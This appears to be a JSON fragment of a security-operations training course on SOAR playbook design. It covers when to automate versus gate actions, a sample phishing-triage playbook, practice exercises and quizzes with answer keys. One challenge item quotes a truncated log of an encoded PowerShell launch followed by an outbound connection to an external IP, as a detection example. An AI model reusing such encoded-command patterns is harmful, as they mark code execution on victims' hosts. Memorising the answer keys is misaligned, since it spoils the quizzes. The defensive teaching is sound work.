            "q": "The artifact's playbook auto-purges a reported phish from all mailboxes when recipients exceed 5. A sprint proposal: 'Gate it at 50 instead; fewer auto-purges, less risk.' The SOAR lead rejects it with one sentence: 'You changed the wrong variable.' What variable decides whether auto-purge is safe; and why is recipient COUNT only a proxy for it?",
            "hint": "Ask what a wrong purge costs at 5 mailboxes versus 50; and what makes the purge RIGHT in either case.",
            "answer": "The deciding variable is the CONFIDENCE in the maliciousness determination, not the size of the audience: a wrong purge at 5 mailboxes is as real an incident as one at 50, merely smaller. Recipient count was a proxy for 'this looks like a real campaign, so evidence is strong'; but the gate belongs on the evidence (IOC verdict, mail-auth analysis, multiple independent reports), which is why the artifact's design pairs the count gate with enrichment steps rather than replacing them."
          },
          "analogy": {
            "model": "A SOAR playbook is an autopilot: it flies the routine cruise flawlessly; holding altitude, following the flight plan, logging everything; so the pilots spend attention on weather, traffic and judgment calls.",
            "breaks": "Autopilots act within physics that never changes; playbooks act inside environments that ADAPT; attackers learn the automation and shape their lures to exploit its rules, which no autopilot faces. And the metaphor hides the blast-radius asymmetry: an autopilot's worst case is a missed altitude, while a playbook's mass-action worst case is a self-inflicted outage across the company; the reason human gates exist on exactly the irreversible steps."
          },
          "practice": {
            "worked": "Read the artifact playbook step by step as its author: trigger user_forwarded_phish; extract_iocs (urls, hashes, sender); reversible, read-only; enrich via virustotal, proxy logs, mail auth; still read-only; the conditional auto-purge gated on recipients > 5; the first WRITE, deliberately scoped; creds_submitted branch (force reset, revoke sessions); identity response because damage starts after the click; else notify and close. Narrate where the automation's authority rises and what evidence each rise in authority is standing on.",
            "step2": "You may add ONE gate to make the creds_submitted branch safer without slowing legitimate response. What do you gate on, and what does the gate prevent?",
            "step2sol": "Gate the forced reset on verification that credentials were ACTUALLY submitted (a successful POST to the phishing page observed in proxy logs, or the harvested-credential pattern confirmed), not merely that the email asked; preventing an attacker from weaponizing the playbook itself: send a credible-looking 'phish' with a login form and trigger fleet-wide password resets and session revocations as a denial-of-service on the identity system.",
            "step3": "The gates are in place. Finish the design: for (a) auto-isolation of workstations, (b) isolation of the primary database server, (c) IOC extraction; state automate-or-gate, and the property of the action that decides.",
            "step3sol": "(a) Automate; workstations are numerous, replaceable and the blast radius of a wrong isolation is one user. (b) Gate with human approval; production-critical, business-impact broad, and a false trigger during a deploy is a self-inflicted outage (the lesson's build-server example). (c) Automate freely; read-only and reversible. The deciding property is blast radius times reversibility, not how often the action occurs.",
            "blank": "Blank slate: your SOC plans its first SOAR deployment. Write the automation policy; the classification of actions by blast radius and reversibility, which get human gates, the dry-run and versioning discipline, and the metrics (MTTA, MTTR, precision, plus one automation-safety metric); that the CISO can sign, including the incident class you deliberately refuse to automate in year one and why."
          },
          "critique": {
            "brief": "A teammate ships this playbook improvement. MTTR improves immediately. Two weeks later, the SOC causes its own outage. Find the conceptual flaw.",
            "code": "trigger: possible_c2_beacon\nsteps:\n  - enrich: dns_logs, proxy_logs\n  - <span class=\"err\">if beacon_score &gt; 0.7: isolate_host(target), notify_owner_after</span>\n  - if persists_24h: escalate_to_ir\n# applied to ALL hosts including build/deploy servers\n# comment: \"score threshold tuned to 0.7; safe and fast\"",
            "fix": "The flaw is uniform automation authority across asset classes: a 0.7 beacon score is a statistical verdict that false-positives on legitimate periodic traffic (build agents, update checkers, monitoring), and auto-isolating a build or production server mid-deploy converts a detection into a self-inflicted outage; the exact failure the lesson's metrics then reward, because MTTR improves while recurrence of outages climbs. The broken assumption is that a tuned threshold substitutes for blast-radius gating. Fix: scope auto-isolation to workstations; servers and production roles require approval, with notify-before-isolate and a documented reversal command."
          },
          "intro": "<p><strong>SOAR</strong> (Security Orchestration, Automation, and Response) uses repeatable <strong>playbooks</strong> to automate tedious SOC steps like extracting indicators (IPs, URLs, hashes), checking VirusTotal, and enriching tickets. Good automation speeds up safe work while keeping a human approval gate before high-impact actions.</p>",
          "explain": "<div class=\"explain\"><h4>What to automate vs. what needs a human</h4><ul><li><strong>Automate freely (low risk, high value)</strong>: parsing phishing emails, looking up hashes/URLs in threat intel, querying SIEM logs, and opening enriched tickets.</li><li><strong>Gate with human approval (high blast radius)</strong>: isolating a Domain Controller, disabling a CEO's account, or bulk-purging emails across thousands of mailboxes when a rule might be a false positive.</li></ul><h4>Measuring SOC performance cleanly</h4><p>Two common metrics are <strong>MTTD</strong> (Mean Time to Detect) and <strong>MTTR</strong> (Mean Time to Respond/Contain). Watch out for vanity metrics: rewarding analysts purely on 'tickets closed per shift' encourages rushing and closing real threats as false positives.</p><h4>Common traps</h4><ul><li>Auto-isolating any server whose 'beacon score > 0.7' without checking asset criticality can take down a production database or Domain Controller on a single false positive.</li></ul></div>",
          "simple": {
            "title": "Playbook steps",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ALERT</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">PLAYBOOK</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ACTION</text></svg>"
          },
          "artifact": {
            "caption": "playbook: phish-report-triage.yaml",
            "type": "policy",
            "body": "trigger: user_forwarded_phish\nsteps:\n  - extract_iocs: urls, attachment_hashes, sender\n  - enrich: virustotal, internal_proxy_logs, mail_auth_headers\n  - <span class=\"hl\">if recipients &gt; 5: purge_message from all mailboxes</span>\n  - if creds_submitted: force_password_reset + revoke_sessions\n  - else: notify_soc + close_ticket\nmetrics:\n  mtta_target: 5m        # time to first analyst action\n  mttr_target: 30m       # containment complete\n  precision_target: 0.8  # true positives / total alerts",
            "notes": "<p><span class=\"an\">Read</span>The auto-purge is gated on <strong>more than five recipients</strong>; blast radius justifies automation. Credential submission triggers identity response, not just mail cleanup, because the damage starts after the click. The precision target keeps tuning pressure on detections.</p>"
          },
          "recall": "Automate enrichment and scoped low-risk steps; keep human approval on high-impact actions like isolating critical servers or mass mailbox purges.",
          "quiz": [
            {
              "q": "In the artifact playbook, why is auto-purge gated on recipients &gt; 5 rather than run on every report?",
              "o": [
                "Mailbox API rate limits make small purges impossible",
                "Automation risk scales with blast radius; mass action needs stronger evidence, single-mailbox cases get analyst review",
                "Purges require executive approval above five mailboxes",
                "VirusTotal enrichment only completes for large campaigns"
              ],
              "a": 1,
              "why": "Mass actions are where a wrong IOC does damage; the gate ties automation authority to evidence strength and scope.",
              "d": {
                "0": "Mailbox API limits do not prevent small purges; and the question is about RISK, not capability. The gate's logic is evidence-versus-blast-radius, which the option never touches.",
                "2": "Executive approval above five mailboxes is a governance invention; the lesson's gate is evidence-scoped, not rank-scoped, and routing routine purges to executives is its own failure mode.",
                "3": "VirusTotal enrichment completion is unrelated to purge scope; enrichment informs the verdict; the count gate ties AUTHORITY to blast radius. The option mixes layers."
              }
            },
            {
              "q": "After SOAR rollout, MTTR (containment complete) drops from 4h to 40m, but incident recurrence doubles. Best interpretation?",
              "o": [
                "The metric improved; declare the program successful",
                "Fast containment without root-cause closure drives recurrence; pair MTTR with detection coverage and root-cause-closure metrics",
                "MTTR should be measured from alert creation instead of detection",
                "Recurrence is statistically unrelated to response metrics"
              ],
              "a": 1,
              "why": "Speed that skips eradication and root cause just resets the clock; a good program measures closure, not only velocity.",
              "d": {
                "0": "Declaring success on one improving metric while recurrence doubles is the exact failure the lesson warns about; speed without root-cause closure resets the clock on the same incidents.",
                "2": "Measuring from alert creation instead of detection changes the numerator's meaning but not the mechanism; recurrence is driven by skipped eradication, not by where the clock starts.",
                "3": "If recurrence doubled in the same period as the change, the relationship is the finding; dismissing it as statistical noise is how bad programs stay confident."
              }
            },
            {
              "q": "Which step must keep a human approval gate even in a mature SOAR deployment?",
              "o": [
                "Extracting IOCs from the reported email",
                "Enrichment lookups against VirusTotal and proxy logs",
                "Mass actions like disabling accounts or isolating hosts with broad business impact",
                "Creating and assigning the incident ticket"
              ],
              "a": 2,
              "why": "Reversible lookups automate freely; actions that stop production or lock out staff deserve an approval step scoped by criticality.",
              "d": {
                "0": "IOC extraction is read-only and reversible; the textbook automation case, the opposite of needing a gate. The option inverts the risk axis.",
                "1": "Enrichment lookups are read-only queries that damage nothing; automate freely. The gate belongs on actions with broad or irreversible impact.",
                "3": "Ticket creation is low-risk bookkeeping; gating it adds latency to every incident for no risk reduction. Reserve gates for mass or irreversible actions."
              }
            },
            {
              "q": "Your SOAR platform's playbooks execute under a service account that, today, holds domain-admin rights 'so no action ever fails'. From the l1 linux lesson's sudoers discipline and this lesson's gating: state the principle the setup violates, and the correct authority model for the automation identity.",
              "o": [
                "Nothing is violated; automation needs full rights to respond at machine speed",
                "It violates least privilege: the automation identity should hold exactly the actions its playbooks perform (a scoped sudoers-style allowlist of specific commands/APIs), with elevated rights only via gated, logged elevation; so a compromised or buggy playbook cannot become domain admin by accident",
                "It violates least privilege, so the fix is removing MFA from the automation account for speed",
                "The principle is separation of duties: give the automation account to two teams jointly"
              ],
              "a": 1,
              "why": "The l1 sudoers lesson's core discipline; grant named commands to named roles, never ALL; maps directly: the playbook is the role, and its authority should be the enumerated union of its steps. Broad automation rights mean any playbook bug or trigger manipulation executes with domain-admin power, at machine speed, without a human in the loop.",
              "d": {
                "0": "Speed never requires domain admin; it requires the RIGHT rights, pre-granted: scoped permissions execute just as fast as broad ones. The option mistakes convenience for a requirement.",
                "2": "MFA on the automation account is an authentication control orthogonal to authorization scope; and removing it widens the attack surface while fixing nothing about excessive privilege. Two different knobs.",
                "3": "Separation of duties splits CONFLICTING powers among people; joint custody of one over-privileged account is an availability and accountability hack, not SoD, and the account is still over-privileged."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "A new SIEM deployment: which onboarding order maximizes early detection value?",
          "o": [
            "DHCP, then printer logs, then badge-reader data",
            "Identity events (logons, MFA changes), endpoint process telemetry, then perimeter/proxy; highest-signal sources first",
            "All sources equally, ordered alphabetically by vendor",
            "Firewall logs only, until the team is trained"
          ],
          "a": 1,
          "why": "Detections chain from identity to endpoint to network; boarding in signal order produces working correlations in weeks, not quarters.",
          "d": {
            "0": "DHCP, printers and badge data are context sources; onboarding them first produces a well-fed SIEM that detects nothing for months. The question asks for DETECTION value, and identity events are its foundation.",
            "2": "Alphabetical vendor order is an arbitrary sequence that front-loads whatever the procurement happened to buy; signal order (identity, endpoint, perimeter) is what makes correlations work in weeks.",
            "3": "Firewall-only onboarding gives perimeter visibility with no identity or endpoint context; correlations like the artifact's 7-second process-to-egress story are impossible, which is the SIEM's actual product."
          }
        },
        {
          "q": "The queue shows a 7-second pairing of an encoded PowerShell process and an outbound flow to a suspicious IP on the same host. What action does this fidelity justify?",
          "ctx": "03:11:02 4688 powershell.exe -enc SQBFAFgA...\n03:11:09 fw allow dst=185.220.101.44:443",
          "o": [
            "Close as duplicate; EDR will handle it automatically",
            "Escalate to incident: correlated process-plus-C2 within one window justifies containment, not just a ticket",
            "Raise the correlation threshold to reduce noise",
            "Email the user to confirm whether the activity was theirs"
          ],
          "a": 1,
          "why": "Multi-source correlation on one host in one window is high-confidence detection; treat it as an incident trigger, not a queue item.",
          "d": {
            "0": "Auto-close on a high-fidelity multi-source correlation is the miss the question is built around; EDR handles endpoint events, not the decision that this pattern warrants containment now.",
            "2": "Raising the threshold to reduce noise discards the very fidelity that makes this alert valuable; the fix for noise is tuning OTHER rules, not dulling the sharpest one.",
            "3": "Emailing the user adds minutes-to-hours and social-engineers easily; an attacker happily confirms 'yes, that was me'. Correlated evidence outranks user testimony."
          }
        },
        {
          "q": "MTTA is 12 minutes and alert volume doubled after new detections shipped. What changes first?",
          "o": [
            "Hire two more analysts immediately",
            "Measure precision per rule and tune or auto-close the noisiest before adding staff",
            "Raise every alert threshold by 50 percent",
            "Move the SOC to 24/7 shift coverage"
          ],
          "a": 1,
          "why": "Volume without precision burns analysts; tune the rules that generate the noise first, then size the team against the honest remainder.",
          "d": {
            "0": "Hiring scales the cost of the noise instead of removing it; two analysts spend their hours on the same false positives. Tune first, then size the team against the honest remainder.",
            "2": "A blanket 50% threshold raise is untuned suppression; it dims real detections along with noise and hides the per-rule precision data you need. Measure per rule.",
            "3": "24/7 coverage is a staffing model, not a volume fix; doubling coverage hours against doubled noise burns more analysts per false positive, faster. Precision is the lever."
          }
        },
        {
          "q": "During an active intrusion, the IR lead wants to wait for 'full certainty' before containing. The counter-argument?",
          "o": [
            "Waiting is correct; premature containment destroys evidence",
            "Containment (isolate, revoke) proceeds in parallel with analysis; delay lets attacker persistence deepen while isolation preserves evidence anyway",
            "Containment requires legal approval in every jurisdiction first",
            "EDR quarantine makes disk forensics impossible"
          ],
          "a": 1,
          "why": "Isolation freezes the attacker without destroying artifacts; the certainty-first stance usually means acting after the exfiltration.",
          "d": {
            "0": "Waiting IS the failure mode: premature CONTAINMENT (isolation) preserves evidence; it is premature ERADICATION that destroys it. The lead has conflated the two.",
            "2": "Legal approval gates disclosure and jurisdiction-specific action, not isolation; waiting on legal while the attacker deepens persistence is the delay the option dresses as process.",
            "3": "EDR quarantine preserves the disk and captures telemetry; it is network isolation, not evidence destruction. The option inverts what quarantine does."
          }
        },
        {
          "q": "Your playbook auto-isolated a build server mid-deploy on a 'C2 beacon' detection. Best design change?",
          "o": [
            "Remove auto-isolation from the playbook entirely",
            "Scope automation by asset criticality: auto-isolate workstations, require approval for server and production roles",
            "Raise the beacon-detection threshold to one hour",
            "Exclude all servers from EDR telemetry to avoid false triggers"
          ],
          "a": 1,
          "why": "Automation authority should match blast radius; criticality-scoped approval keeps the speed where it is safe and judgment where it is not.",
          "d": {
            "0": "Removing auto-isolation entirely discards the speed benefit on workstations, where wrong isolations cost one user; the fix is scoping authority, not amputation.",
            "2": "Raising the beacon threshold to one hour dulls detection for every host to protect one class of asset; asset-criticality scoping achieves the protection without blunting the rule.",
            "3": "Excluding servers from EDR telemetry blinds you to exactly the intrusions that matter most; it trades a false-positive nuisance for real coverage loss on crown jewels."
          }
        }
      ]
    }
  ]
});
